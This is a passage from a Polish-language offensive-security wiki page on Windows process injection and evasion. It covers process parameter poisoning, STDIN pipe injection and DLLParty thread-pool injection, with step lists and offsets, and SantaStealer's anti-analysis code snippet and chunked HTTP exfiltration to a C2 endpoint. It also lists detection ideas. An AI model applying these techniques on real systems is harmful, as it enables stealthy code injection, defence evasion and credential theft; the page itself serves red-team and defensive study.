NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Wykonywanie skopiowanego bufora parametrów

Skopiowany obszar parametrów ma zwykle uprawnienia `RW`, a nie jest wykonywalny. Typowy łańcuch P3 wygląda następująco:

1. Utwórz proces normalnie (bez wstrzymania)
2. Nadaj wybranej stronie parametrów uprawnienia do wykonywania za pomocą `NtProtectVirtualMemory` / `VirtualProtectEx`
3. Użyj ponownie uchwytu głównego wątku zwróconego już w `PROCESS_INFORMATION`
4. Przekieruj wykonanie za pomocą `NtSetContextThread` (`CONTEXT_CONTROL`, nadpisz `RIP`)

W przeciwieństwie do klasycznych metod przejmowania wątku, **nie wymaga** użycia `SuspendThread` / `ResumeThread`; kontekst można zmienić bezpośrednio za pomocą zwróconego uchwytu głównego wątku.

Pozwala to uniknąć kilku interfejsów API często monitorowanych pod kątem wstrzykiwania:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- często również `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Ograniczenie związane z bajtami null i etapowany kod powłoki

Wszystkie trzy nośniki zawierają **dane tekstowe lub dane podobne do tekstu**, dlatego surowy ładunek zawierający `0x00` zostaje obcięty podczas transferu. Praktycznym obejściem jest **pierwszy etap bez bajtów null** , który odtwarza stałe wartości w czasie wykonywania, a następnie ładuje dowolny drugi etap.

Prosty wzorzec polega na syntezie stałych z użyciem XOR:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

Dzięki temu pierwszy etap może tworzyć na stosie ciągi znaków, argumenty API, ścieżki DLL lub program ładujący kod powłoki drugiego etapu, nie osadzając bajtów null w przesyłanym parametrze.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>Wywołania API oparte na stosie z pierwszego etapu

Gdy pierwszy etap musi wywoływać interfejsy API, takie jak `LoadLibraryA`, może:

- umieścić ciąg znaków/bufor na stosie procesu docelowego
- zarezerwować **32-bajtowy obszar cienia x64**
- ustawić `RCX`, `RDX`, `R8`, `R9` na stałe wartości lub wskaźniki względem `RSP`
- utrzymać `RSP` **wyrównany do 16 bajtów** przed wywołaniem

Drugi etap można następnie skopiować ze stosu do obszaru pamięci przydzielonego z atrybutem `PAGE_READWRITE`, zmienić jego ochronę na `PAGE_EXECUTE_READ` za pomocą `VirtualProtect` i przekazać do niego sterowanie, unikając bezpośredniego przydzielania pamięci RWX.

### <span class="translation-source-anchor" id="detection-ideas"></span>Pomysły na wykrywanie

Dobre możliwości wykrywania wskazane przez autorów:

- `VirtualProtectEx` / `NtProtectVirtualMemory` zmieniające **strony parametrów procesu na wykonywalne**
- po tej zmianie ochrony następuje `SetThreadContext` / `NtSetContextThread`
- zdalne odczyty `PEB`, a następnie `RTL_USER_PROCESS_PARAMETERS`
- nietypowo długie lub o wysokiej entropii wartości `lpCommandLine`, `lpEnvironment` albo `STARTUPINFO.lpReserved` podczas tworzenia procesu

### <span class="translation-source-anchor" id="notes"></span>Uwagi

- P3 to **metoda transferu między procesami**, a nie samodzielny, kompletny mechanizm wykonania: skopiowany parametr nadal wymaga zmiany uprawnień na wykonywanie oraz metody przekierowania wykonania.
- Autorzy rozważali `RtlCreateProcessReflection` / Dirty Vanity, ale odrzucili tę metodę, ponieważ wewnętrznie korzysta z podejrzanych funkcji podstawowych, takich jak `NtWriteVirtualMemory` i `NtCreateThreadEx`.

Informacje o dostarczaniu ładunku do **istniejącego** procesu Windows za pośrednictwem opisów wątków, a następnie przejęciu adresu powrotu oczekującego wątku, znajdziesz w artykule [Przejmowanie wątków przez wywołanie ich nazwą i przejmowanie oczekujących wątków](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Wstrzykiwanie przez potok STDIN konsoli

Interaktywny proces potomny konsoli może również służyć jako **mechanizm transferu ładunku**. Wstrzykujący przekierowuje standardowe wejście procesu potomnego do potoku i wysyła znacznik, a następnie shellcode. Gdy program konsolowy wczyta dane do własnej prywatnej pamięci, wstrzykujący odnajduje ten bufor, nadaje mu uprawnienia do wykonywania i przekierowuje do niego wątek procesu potomnego. Pozwala to uniknąć użycia `VirtualAllocEx` i `WriteProcessMemory`, ale nadal jest to wstrzykiwanie do procesu, a nie ogólna metoda omijania EDR.<sup>[[41]](#references)</sup>

Mimo określenia „potok nazwany” implementacja referencyjna wywołuje `CreatePipe`, który tworzy **potok anonimowy**. System Windows implementuje potoki anonimowe za pomocą wewnętrznych obiektów potoków o unikatowych nazwach, ale PoC nie wybiera ścieżki `\\.\pipe\<name>` ani nie wywołuje `CreateNamedPipe`. Tworzy uchwyty dziedziczne z domyślnym deskryptorem zabezpieczeń, umieszcza uchwyt odczytu w `STARTUPINFO.hStdInput`, ustawia `STARTF_USESTDHANDLES` i uruchamia nowy proces potomny z włączonym dziedziczeniem uchwytów. Dlatego to PoC uruchamia dostarczony plik wykonywalny konsoli; nie podłącza jego potoku do istniejącego procesu.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>Przykładowy przebieg działania

Implementacja wykorzystuje następujący ciąg:<sup>[[41]](#references)</sup>

1. Utwórz anonimowe pary potoków dla `STDIN` i `STDOUT` procesu potomnego. Wyłącz dziedziczenie dla dwóch uchwytów po stronie procesu nadrzędnego i zamknij kopie uchwytów po stronie procesu potomnego w procesie nadrzędnym po utworzeniu procesu.
2. Uruchom interaktywny plik wykonywalny, taki jak `netsh.exe` lub `nslookup.exe`, z flagą `CREATE_NEW_CONSOLE`. Proces potomny dziedziczy przekierowane standardowe uchwyty.
3. Wyślij całą binarną tablicę `rawData` za pomocą `WriteFile` przez uchwyt `STDIN` po stronie procesu nadrzędnego. Program konsoli odczytuje bajty i pozostawia ich kopię w jednym ze swoich prywatnych, zatwierdzonych obszarów pamięci.
4. Przejdź przestrzeń adresową procesu potomnego za pomocą `VirtualQueryEx`, odczytaj potencjalne obszary `MEM_PRIVATE` za pomocą `ReadProcessMemory` i wyszukaj znacznik na początku `rawData`.
5. Zmień uprawnienia odnalezionego bufora na `PAGE_EXECUTE_READWRITE` za pomocą `VirtualProtectEx`.
6. Znajdź główny wątek, wstrzymaj go, ustaw `RIP` na `found_address + 0x19` za pomocą `NtSetContextThread`, a następnie wznów jego działanie.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

Dostarczona implementacja jest przeznaczona wyłącznie dla x64: modyfikuje `CONTEXT.Rip`, a osadzony ładunek to powłokowy kod maszynowy x64. `rawData` zaczyna się 25-bajtowym znacznikiem, więc wykonywalne bajty rozpoczynają się pod offsetem szesnastkowym `0x19`. Zastępując ładunek, zachowaj ten układ albo odpowiednio zaktualizuj znacznik, wektor wyszukiwania, rozmiar tablicy i offset wykonania. Komentarze w kodzie źródłowym wymieniają również `0x0A`, `0x0D` i `0x1A` jako niedozwolone znaki. Ten przebieg nie zmienia tokenu ani uprawnień procesu potomnego.<sup>[[41]](#references)</sup>

Informacje o małych pomocniczych programach natywnych i wzorcach kompilacji ładunków znajdziesz w sekcji [Ładunki C dla systemu Windows](windows-local-privilege-escalation/windows-c-payloads.md).

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Wstrzykiwanie biblioteki DLL jako wywołania zwrotnego puli wątków bez powłokowego kodu maszynowego (DLLParty)

DLLParty dostosowuje wstrzykiwanie do puli wątków w stylu PoolParty, aby istniejący wątek roboczy procesu docelowego wywołał `LoadLibraryA` zamiast wykonywać wstrzyknięty kod pośredniczący wywołania zwrotnego. Mechanizmem dyspozycji jest zdarzenie zakończenia `TP_DIRECT` umieszczone w kolejce portu zakończeń operacji we/wy puli procesu docelowego. Nie omija to uprawnień procesu: PoC wywołuje `OpenProcess(PROCESS_ALL_ACCESS)` i wymaga pamięci procesu docelowego z prawami odczytu i zapisu oraz uchwytów fabryki wątków roboczych i portu zakończeń operacji we/wy, które można powielać.<sup>[[46]](#references)[[47]](#references)</sup>

W systemie Windows x64 wątek roboczy przekazuje w `RCX`, pierwszym argumencie wywołania zwrotnego, wskaźnik do obiektu `TP_CALLBACK_INSTANCE` przechowywanego na jego stosie. `LoadLibraryA` interpretuje ten sam wskaźnik jako `LPCSTR`. W testowanej ścieżce `TppWorkerThread` tworzy wskaźnik pod adresem `RSP+0x178`, a pierwszy zwykły zapis do tego obiektu następuje pod adresem `RSP+0x1d0`. Ścieżka biblioteki DLL zakończona znakiem null, mieszcząca się w tym prefiksie o długości 0x58 bajtów, może więc znaleźć się na początku obiektu instancji i nie zostanie nadpisana przed wywołaniem. To obserwacja dotycząca konkretnej kompilacji, a nie udokumentowana gwarancja ABI systemu Windows.<sup>[[46]](#references)[[47]](#references)</sup>

Przykładowy przebieg działania:<sup>[[46]](#references)[[47]](#references)</sup>

1. Wylicz uchwyty procesu docelowego za pomocą `NtQuerySystemInformation(SystemHandleInformation)` i zidentyfikuj `TpWorkerFactory`, sprawdzając typy obiektów. Powiel uchwyt fabryki wątków roboczych i pobierz informacje `WorkerFactoryBasicInformation`; `StartParameter` wskazuje zdalny obiekt `TP_POOL`. Pomiń fabryki, dla których `TotalWorkerCount == 0`.
2. Odczytaj `TP_POOL.CompletionPort` i przejdź przez prywatną listę wątków roboczych puli. W testowanej kompilacji Windows 10 19045 x64 (`ntdll.dll 10.0.19041.4842`) jej początek znajduje się pod adresem `pool+0x60`; każde łącze pod adresem `worker+0x10`, dlatego slot instancji wywołania zwrotnego pod adresem `worker+0x38` jest równy `link+0x28`. PoC sprawdza wyrównanie wskaźników, wzajemność łączy, przynależność do puli, niezerowe identyfikatory wątków, powtarzające się węzły oraz stabilność początku listy.
3. Zapisz ścieżkę DLL w **każdym** odzyskanym slocie wątku roboczego, ponieważ oczekujące zakończenie może zostać obsłużone przez dowolny wątek. Umieść obiekt `TP_DIRECT` z `Callback = LoadLibraryA` w zapisywalnej pamięci procesu docelowego. PoC używa `last_slot-0x500` na stosie wątku roboczego zamiast `VirtualAllocEx`; to przesunięcie ustalono eksperymentalnie i nie może kolidować z aktywnymi danymi na stosie.
4. Zduplikuj uchwyt portu zakończeń procesu docelowego i wywołaj `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`. Adres zdalnego obiektu `TP_DIRECT` jest kluczem zakończenia. Istniejący wątek roboczy wywołuje następnie `LoadLibraryA`, używając nadpisanego wskaźnika instancji wywołania zwrotnego, aby załadować DLL, do której proces docelowy ma już dostęp.

PoC przyjmuje PID procesu docelowego (`DLLParty.exe <target_pid>`) i używa zakodowanej na stałe ścieżki DLL w `DLLParty.cpp`; przed kompilacją pliku wykonywalnego x64 ustaw ścieżkę dostępną dla procesu docelowego. Wykorzystuje również adres `LoadLibraryA` z własnego procesu jako zdalne wywołanie zwrotne, zakładając więc, że ten adres jest prawidłowy w procesie docelowym. Kod nie sprawdza długości ścieżki względem prefiksu o rozmiarze 0x58 bajtów ani tego, czy podczas przechodzenia listy wątków roboczych znaleziono slot przed odwołaniem się do ostatniego elementu. Ponownie zweryfikuj prywatne przesunięcia, układ stosu i dostępną przestrzeń zapisywalną dla docelowej kompilacji. Pominięcie `CreateRemoteThreadEx`, kodu powłoki i `VirtualAllocEx` nie eliminuje zapisów między procesami ani telemetrii ładowania DLL.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>Taktyki SantaStealer: unikanie wykrycia bezplikowego i kradzież poświadczeń

SantaStealer (znany też jako BluelineStealer) pokazuje, jak współczesne złodzieje informacji łączą omijanie AV, mechanizmy antyanalizy i dostęp do poświadczeń w jednym procesie.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Ograniczanie według układu klawiatury i opóźnianie w piaskownicy

- Flaga konfiguracji (`anti_cis`) wylicza zainstalowane układy klawiatury za pomocą `GetKeyboardLayoutList`. Jeśli zostanie znaleziony układ cyrylicy, próbka tworzy pusty znacznik `CIS` i kończy działanie przed uruchomieniem modułów kradnących dane, dzięki czemu nigdy nie aktywuje się w wykluczonych lokalizacjach, a jednocześnie pozostawia artefakt przydatny do wyszukiwania.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Wielowarstwowa logika `check_antivm`

- Wariant A przechodzi przez listę procesów, oblicza skrót każdej nazwy za pomocą niestandardowej sumy kontrolnej z przesuwaniem i porównuje go z osadzonymi listami blokowanych programów-debuggerów i piaskownic; powtarza obliczanie sumy kontrolnej dla nazwy komputera i sprawdza katalogi robocze, takie jak `C:\analysis`.
- Wariant B analizuje właściwości systemu (minimalną liczbę procesów, niedawny czas działania), wywołuje `OpenServiceA("VBoxGuest")`, aby wykryć dodatki VirtualBox, i wykonuje pomiary czasu przed uśpieniem i po nim, by wykryć wykonywanie krokowe. Każde wykrycie przerywa działanie przed uruchomieniem modułów.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Bezplikowy moduł pomocniczy i podwójne ładowanie refleksyjne ChaCha20

- Główna biblioteka DLL lub plik EXE zawiera moduł pomocniczy do kradzieży poświadczeń Chromium, który jest zapisywany na dysku albo ręcznie mapowany w pamięci; w trybie bezplikowym samodzielnie rozwiązuje importy i relokacje, więc nie zapisuje żadnych artefaktów modułu pomocniczego.
- Ten moduł pomocniczy przechowuje bibliotekę DLL drugiego etapu, dwukrotnie zaszyfrowaną ChaCha20 (dwa klucze 32-bajtowe i 12-bajtowe wartości nonce). Po obu etapach przetwarzania refleksyjnie ładuje zawartość binarną (bez użycia `LoadLibrary`) i wywołuje eksportowane funkcje `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup`, wywodzące się z [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption).<sup>[[25]](#references)</sup>
- Procedury ChromElevator wykorzystują refleksyjne wydrążanie procesów za pomocą bezpośrednich wywołań systemowych, aby wstrzyknąć kod do działającej przeglądarki Chromium, przejąć klucze AppBound Encryption oraz odszyfrować hasła, pliki cookie i numery kart kredytowych bezpośrednio z baz SQLite, mimo wzmocnień ABE.


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Modułowa kolekcja w pamięci i eksfiltracja przez HTTP w porcjach

- `create_memory_based_log` iteruje po globalnej tabeli wskaźników funkcji `memory_generators` i uruchamia po jednym wątku dla każdego włączonego modułu (Telegram, Discord, Steam, zrzuty ekranu, dokumenty, rozszerzenia przeglądarki itp.). Każdy wątek zapisuje wyniki do współdzielonych buforów i po około 45-sekundowym oknie oczekiwania na zakończenie zgłasza liczbę plików.
- Po zakończeniu wszystko jest pakowane do archiwum za pomocą statycznie dołączonej biblioteki `miniz` jako `%TEMP%\\Log.zip`. `ThreadPayload1` następnie odczekuje 15 s i przesyła archiwum w porcjach po 10 MB metodą HTTP POST do `http://<C2>:6767/upload`, podszywając się pod granicę `multipart/form-data` używaną przez przeglądarkę (`----WebKitFormBoundary***`). Każda porcja zawiera `User-Agent: upload`, `auth: <build_id>`, opcjonalnie `w: <campaign_tag>`, a w ostatniej porcji dodawane jest `complete: true`, aby serwer C2 wiedział, że składanie archiwum zostało zakończone.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Zaawansowane techniki unikania wykrycia: precyzyjne podmienianie modułów](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Zestaw kryształów – blog](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – Stosy wywołań: koniec z bezkarnością złośliwego oprogramowania](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – dokumentacja](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – przykład](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – przykład](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – podszywanie się pod stos wywołań w PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – Nowy łańcuch infekcji i zaciemnianie kodu oparte na ConfuserEx w kradzieżu danych DarkCloud](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – Czy można ufać modelowi zero trust? Omijanie kontroli stanu urządzenia w Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – Przed ToolShell: analiza wcześniejszych operacji ransomware grupy Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading: nadużywanie przekazywanych eksportów](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Wykaz przekazywanych eksportów w Windows 11 (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – Kolejność wyszukiwania bibliotek DLL](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – Zabezpieczenia procesów i prawa dostępu](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – Dokumentacja EKU (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – Monitor procesów](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [Program uruchamiający CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – Zwalczanie EDR-ów dzięki ochronie zapewnianej przez Protected Process Light (PPL)](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – Przełamywanie ochronnej powłoki programu Windows Defender techniką przekierowania folderu](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – dokumentacja polecenia mklink](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – Pod czystą zasłoną: od RAT-a przez buildera po programistę](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealer nadchodzi: nowy, ambitny program wykradający dane](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – odszyfrowywanie szyfrowania Chrome App Bound](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader: zwalczanie złośliwego oprogramowania Node.js za pomocą śledzenia API](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [Śpiąca królewna: usypianie Adaptix za pomocą Crystal Palace](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – zatruwanie parametrów procesów](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange Cyberobrona – p3-loader](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [Śpiąca królewna II: CFG, CET i fałszowanie stosu](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Obfuskacja uśpienia Ekko](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com – ukrywanie ETW w .NET](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com – Nadużywanie Chrome Remote Desktop w operacjach zespołu Red Team: praktyczny przewodnik](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research – BTR Reforged: wykorzystanie sterownika naprawczego programu Defender jako prymitywu operacji w jądrze](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Dump-GUY – BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [Kod towarzyszący Function Peekaboo od MDSec](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec – Function Peekaboo: tworzenie samomaskujących się funkcji za pomocą LLVM](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Learn – VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT – kod źródłowy InjectSetConsole](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn – funkcja CreatePipe](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn – tworzenie procesu potomnego z przekierowanym wejściem i wyjściem](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy: odświeżanie narzędzi C# za pomocą WasmForge](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - kompilowanie projektów C# / .NET](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [Proof of concept DLLParty i kod źródłowy](https://github.com/epersic/DLLParty)
- [47] [DLLParty — nadużywanie wewnętrznych mechanizmów puli wątków do wstrzykiwania bibliotek DLL bez kodu powłoki](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [Zbiór danych testowych EMBER2024 i narzędzia thrember](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [Wykorzystanie EMBER2024 do oceny implantów zespołów red team](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – omijanie mechanizmów wykrywania opartych na uczeniu maszynowym](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – oparty na XAML framework ładowania .NET NetamLoader](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – wyliczenie AMSI_RESULT](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – metoda IAntimalware::Scan](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - analiza techniczna 2CLoader](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [Omówienie tprtdll-Injection i wykaz eksportów](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [Proof of concept samodzielnego wstrzykiwania Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [Proof of concept wstrzykiwania między procesami Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [Artykuł badawczy o przemycaniu ScriptBlocków](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [BC-SECURITY — PoC przemycania bloków skryptów PowerShell](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [Opis przemycania bloków skryptów iPurple](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
